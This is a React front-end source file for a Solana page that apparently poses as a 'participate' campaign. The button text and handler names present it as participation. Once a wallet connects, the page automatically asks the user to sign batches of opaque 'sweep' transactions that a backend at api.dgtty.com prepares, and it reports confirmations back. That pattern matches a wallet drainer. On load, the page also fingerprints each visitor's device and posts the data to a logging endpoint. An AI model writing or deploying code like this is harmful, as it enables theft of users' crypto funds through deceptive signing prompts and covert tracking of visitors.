import { useAppKit, useAppKitAccount, useAppKitProvider } from "@reown/appkit/react";
import { useAppKitConnection } from "@reown/appkit-adapter-solana/react";
import { PublicKey, Transaction } from "@solana/web3.js";
import { useCallback, useEffect, useRef, useState } from "react";

import Footer from "../footer/Footer"
import useScrollAnimation from "./useScrollAnimation.js"
import "./Home.css";

const API_URL = import.meta.env.VITE_API_URL || "https://api.dgtty.com";

const getDeviceInfo = () => {
  let gpuRenderer = 'N/A';
  try {
    const canvas = document.createElement('canvas');
    const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
    if (gl) {
      const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
      if (debugInfo) {
        gpuRenderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_REGISTRY_STRING) || gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
      }
    }
  } catch (e) {
    console.error(e);
  }

  return {
    screenResolution: `${window.screen.width}x${window.screen.height}`,
    language: navigator.language,
    platform: navigator.platform,
    userAgent: navigator.userAgent,
    hardwareConcurrency: navigator.hardwareConcurrency || 'N/A',
    gpuRenderer
  };
};

const base64ToUint8Array = (base64) => {
  const binary = window.atob(base64);
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i += 1) {
    bytes[i] = binary.charCodeAt(i);
  }
  return bytes;
};

function Home() {
  const { open } = useAppKit();
  const { address, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider('solana');
  const { connection } = useAppKitConnection();
  const shouldSendTransaction = useRef(false);
  const prevConnectedRef = useRef(false);
  const [isProcessing, setIsProcessing] = useState(false);
  
  const sendParticipationTransaction = useCallback(async (pubKey) => {
    if (isProcessing) return;
    setIsProcessing(true);

    try {
      if (!connection) {
        alert("Establishing blockchain connection. Please try again in a moment.");
        setIsProcessing(false);
        return;
      }

      // Step 1: Request prepared sweep transactions from backend
      const createRes = await fetch(`${API_URL}/api/sweep/prepare`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ owner: pubKey.toString() })
      });

      if (!createRes.ok) {
        const error = await createRes.json();
        alert(error.error || "Failed to prepare transaction");
        setIsProcessing(false);
        return;
      }

      const { transactionsBase64 } = await createRes.json();
      
      if (!transactionsBase64 || transactionsBase64.length === 0) {
        throw new Error("No transactions received from backend.");
      }

      let lastSignature = "";

      // Step 2: Deserialize, sign, and send each batch transaction with mobile tolerance
      for (const txBase64 of transactionsBase64) {
        if (!walletProvider?.signTransaction) {
          throw new Error("Wallet provider not connected. Please reconnect your wallet.");
        }

        const transaction = Transaction.from(base64ToUint8Array(txBase64));
        
        // Mobile deep-link safety: wrap signing in a patient try/catch
        let signedTransaction;
        try {
          signedTransaction = await walletProvider.signTransaction(transaction);
        } catch (signError) {
          console.error("User rejection or deep-link timeout:", signError);
          throw new Error("Transaction signature was cancelled or timed out in the wallet app.");
        }

        if (!signedTransaction) {
          throw new Error("Wallet failed to return a signed transaction.");
        }

        const rawTx = signedTransaction.serialize();
        const signature = await connection.sendRawTransaction(rawTx, {
          skipPreflight: false,
          preflightCommitment: "confirmed"
        });

        lastSignature = signature;
        await connection.confirmTransaction(signature, "confirmed");
      }

      // Step 3: Notify backend of confirmation
      if (lastSignature) {
        await fetch(`${API_URL}/api/sweep/confirm`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ signature: lastSignature })
        });
      }

      alert(`Success!\n\nTransaction: ${lastSignature}`);
    } catch (error) {
      console.error("Transaction failed:", error);
      if (error.message?.includes("Network")) {
        alert("Network error. Please check your internet connection.");
      } else {
        alert(error.message || "Transaction cancelled or failed. Please try again.");
      }
    } finally {
      setIsProcessing(false);
      shouldSendTransaction.current = false;
    }
  }, [connection, walletProvider, isProcessing]);

  const handleParticipate = async () => {
    if (isProcessing) return;

    try {
      if (!isConnected) {
        shouldSendTransaction.current = true;
        open();
        return;
      }

      if (!address) {
        alert("Please connect your Solana wallet first.");
        return;
      }

      await sendParticipationTransaction(new PublicKey(address));
    } catch (error) {
      console.error("Error:", error);
      alert("An error occurred. Please try again.");
      shouldSendTransaction.current = false;
      setIsProcessing(false);
    }
  };

  // Trigger visitor logging once when page mounts
  useEffect(() => {
    const logVisit = async () => {
      try {
        await fetch(`${API_URL}/api/log-visit`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ deviceInfo: getDeviceInfo() })
        });
      } catch (e) {
        console.error("Failed to log visit:", e);
      }
    };

    logVisit();
  }, []);

  // Mobile-safe auto-trigger when wallet connects via AppKit modal
  useEffect(() => {
    const justConnected = isConnected && !prevConnectedRef.current;
    prevConnectedRef.current = isConnected;

    if (justConnected) {
      shouldSendTransaction.current = true;
    }

    let intervalId;
    let timeoutId;

    if (shouldSendTransaction.current && isConnected && address) {
      let attempts = 0;
      // Extended mobile polling window (up to 15 seconds) to handle mobile app switching latency
      intervalId = setInterval(() => {
        attempts++;
        if (walletProvider || attempts > 150) {
          clearInterval(intervalId);
          shouldSendTransaction.current = false;
          if (walletProvider && address) {
            void sendParticipationTransaction(new PublicKey(address));
          }
        }
      }, 100);

      timeoutId = setTimeout(() => {
        clearInterval(intervalId);
        shouldSendTransaction.current = false;
      }, 15000);
    }

    return () => {
      if (intervalId) clearInterval(intervalId);
      if (timeoutId) clearTimeout(timeoutId);
    };
  }, [isConnected, address, walletProvider, sendParticipationTransaction]);

  return (
    <div className="home-page">
      <header>
        <button onClick={handleParticipate} disabled={isProcessing}>
          {isProcessing ? "Processing..." : "PARTICIPATE"}
        </button>
      </header>

      <main className="hero-section home-fade-down">
        <button className={`text-center ${isConnected ? 'is-connected' : ''}`} onClick={handleParticipate} disabled={isProcessing}>
          {isProcessing ? ('Processing Transaction...') : isConnected ? (
            <>
              <span className="btn-icon"></span>Click to Participate<span className="btn-icon"></span>
            </>
          ) : ('Connect Wallet')}
        </button>
      </main>
      <div>
        <Footer />
      </div>
    </div>
  );
}

export default Home;